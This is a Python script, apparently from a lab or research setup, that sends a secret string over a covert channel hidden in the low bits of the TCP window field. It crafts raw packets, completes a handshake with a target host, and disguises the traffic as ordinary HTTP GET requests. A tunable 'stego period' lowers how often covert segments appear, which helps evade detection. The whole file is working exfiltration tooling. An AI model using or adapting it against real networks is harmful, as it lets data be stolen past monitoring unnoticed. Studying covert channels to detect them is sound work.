#!/usr/bin/env python3
import argparse
import configparser
import os
import random
import socket
import sys
import time

import covert_channel as cc
import tcpkit

HERE = os.path.dirname(os.path.abspath(__file__))


def load_conf(path):
    parser = configparser.ConfigParser()
    conf = {}
    loaded = parser.read(path, encoding='utf-8')
    if loaded and parser.has_section('attacker'):
        conf = dict(parser['attacker'])
    return conf


def local_ip_toward(dst):
    s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
    try:
        s.connect((dst, 9))
        return s.getsockname()[0]
    finally:
        s.close()


def main():
    conf = load_conf(os.path.join(HERE, 'attacker.conf'))
    ap = argparse.ArgumentParser(description='TCP window LSB covert channel sender')
    ap.add_argument('--secret', help='secret string (default: contents of secret.txt)')
    ap.add_argument('--target', default=conf.get('target_ip', '203.0.113.20'))
    default_port = int(conf['covert_port']) if conf.get('covert_port', '').isdigit() else 9000
    default_field = int(conf['field_id']) if conf.get('field_id', '').isdigit() else 0
    ap.add_argument('--port', type=int, default=default_port)
    ap.add_argument('--field', type=int, default=default_field, help='0=win_lsb4 1=win_lsb2 2=win_lsb1')
    ap.add_argument('--key', default=conf.get('channel_key', ''))
    ap.add_argument('--base-window', type=int, default=int(conf.get('base_window', 64240)))
    ap.add_argument('--redundancy', type=int, default=int(conf.get('redundancy', 2)))
    ap.add_argument('--stego-period', type=int, default=int(conf.get('stego_period', 1)), help='1=loud; N=one covert segment per N')
    ap.add_argument('--seg-delay', type=float, default=float(conf.get('seg_delay', 0.02)))
    ap.add_argument('--handshake-timeout', type=float, default=float(conf.get('handshake_timeout', 3.0)))
    ap.add_argument('--src', default=None, help='override source IP')
    args = ap.parse_args()
    if args.stego_period < 1:
        ap.error('--stego-period must be >= 1')

    if args.secret is None:
        try:
            with open(os.path.join(HERE, 'secret.txt')) as f:
                args.secret = f.read().strip()
        except FileNotFoundError:
            args.secret = 'NO_SECRET'
    secret = args.secret.encode('utf-8', 'replace')

    field = cc.field_by_id(args.field)
    src = args.src or local_ip_toward(args.target)
    dst = args.target
    dport = args.port
    sport = random.randint(20000, 60000)
    isn = random.randint(0, 0xFFFFFFFF)
    ip_id = random.randint(1, 0x7FFF)
    payload = b'GET / HTTP/1.1\r\nHost: target\r\nUser-Agent: curl/7.8\r\n\r\n'

    print(f'[attacker] {src}:{sport} -> {dst}:{dport}  field={field.name}  secret={len(secret)} bytes  redundancy={args.redundancy}  stego_period={args.stego_period}')

    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_RAW)
        s.setsockopt(socket.IPPROTO_IP, socket.IP_HDRINCL, 1)
        rs = socket.socket(socket.AF_INET, socket.SOCK_RAW, socket.IPPROTO_TCP)
        rs.settimeout(0.25)
    except PermissionError:
        print('ERROR: raw socket needs root. Re-run with sudo.', file=sys.stderr)
        sys.exit(1)

    def send(tcp_fields, data=b''):
        nonlocal ip_id
        seg = tcpkit.build_tcp_packet(src, dst, tcp_fields, data)
        ip = tcpkit.build_ip(src, dst, len(seg), ip_id=ip_id)
        ip_id = (ip_id + 1) & 0xFFFF
        s.sendto(ip + seg, (dst, 0))

    def wait_syn_ack(expected_ack, timeout):
        deadline = time.monotonic() + timeout
        while time.monotonic() < deadline:
            try:
                pkt = rs.recv(65535)
            except socket.timeout:
                continue
            ip = tcpkit.parse_ip_packet(pkt)
            if ip is None or ip['proto'] != socket.IPPROTO_TCP:
                continue
            if ip['src'] != dst or ip['dst'] != src:
                continue
            tcp = tcpkit.parse_tcp(ip['payload'])
            if tcp is None:
                continue
            if (tcp['sport'] == dport and tcp['dport'] == sport
                    and tcp['flag_syn'] and tcp['flag_ack']
                    and tcp['ack'] == expected_ack):
                return tcp['seq']
        return None

    log_file = conf.get('log_file', '/var/log/covert_send.log')
    try:
        logfh = open(log_file, 'a')
    except PermissionError:
        logfh = None

    def log_event(msg):
        if logfh:
            logfh.write(f"{time.strftime('%Y-%m-%d %H:%M:%S')} {msg}\n")
            logfh.flush()

    send({'sport': sport, 'dport': dport, 'seq': isn, 'ack': 0, 'flag_syn': 1,
          'window': args.base_window})
    seq = (isn + 1) & 0xFFFFFFFF
    srv_seq = wait_syn_ack(seq, args.handshake_timeout)
    rs.close()
    if srv_seq is None:
        s.close()
        log_event(f'BLOCKED handshake timeout dst={dst}:{dport}')
        if logfh:
            logfh.close()
        print(f'[attacker] handshake timed out waiting for SYN-ACK from {dst}:{dport}', file=sys.stderr)
        sys.exit(1)
    ack = (srv_seq + 1) & 0xFFFFFFFF
    send({'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
          'flag_ack': 1, 'window': args.base_window})
    time.sleep(args.seg_delay)

    values = cc.encode(secret, field, redundancy=args.redundancy)
    covert_sent = 0
    total_sent = 0
    cur_win = args.base_window
    for v in values:
        tf = {'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
              'flag_psh': 1, 'flag_ack': 1, 'window': args.base_window}
        field.embed(tf, v, base_window=args.base_window, channel_key=args.key)
        cur_win = tf['window']
        send(tf, payload)
        seq = (seq + len(payload)) & 0xFFFFFFFF
        covert_sent += 1
        total_sent += 1
        time.sleep(args.seg_delay)
        for _ in range(args.stego_period - 1):
            send({'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
                  'flag_psh': 1, 'flag_ack': 1, 'window': cur_win}, payload)
            seq = (seq + len(payload)) & 0xFFFFFFFF
            total_sent += 1
            time.sleep(args.seg_delay)

    send({'sport': sport, 'dport': dport, 'seq': seq, 'ack': ack,
          'flag_fin': 1, 'flag_ack': 1, 'window': cur_win})
    s.close()

    density = covert_sent / total_sent if total_sent else 0
    log_event(f'SENT dst={dst}:{dport} field={field.name} segments={total_sent} covert={covert_sent}')
    if logfh:
        logfh.close()
    print(f'[attacker] done: {total_sent} segments ({covert_sent} covert, density {density:.2f}) to {dst}:{dport}')
    print(f'[attacker] secret sent: "{secret.decode("utf-8", "replace")}"')


if __name__ == '__main__':
    main()
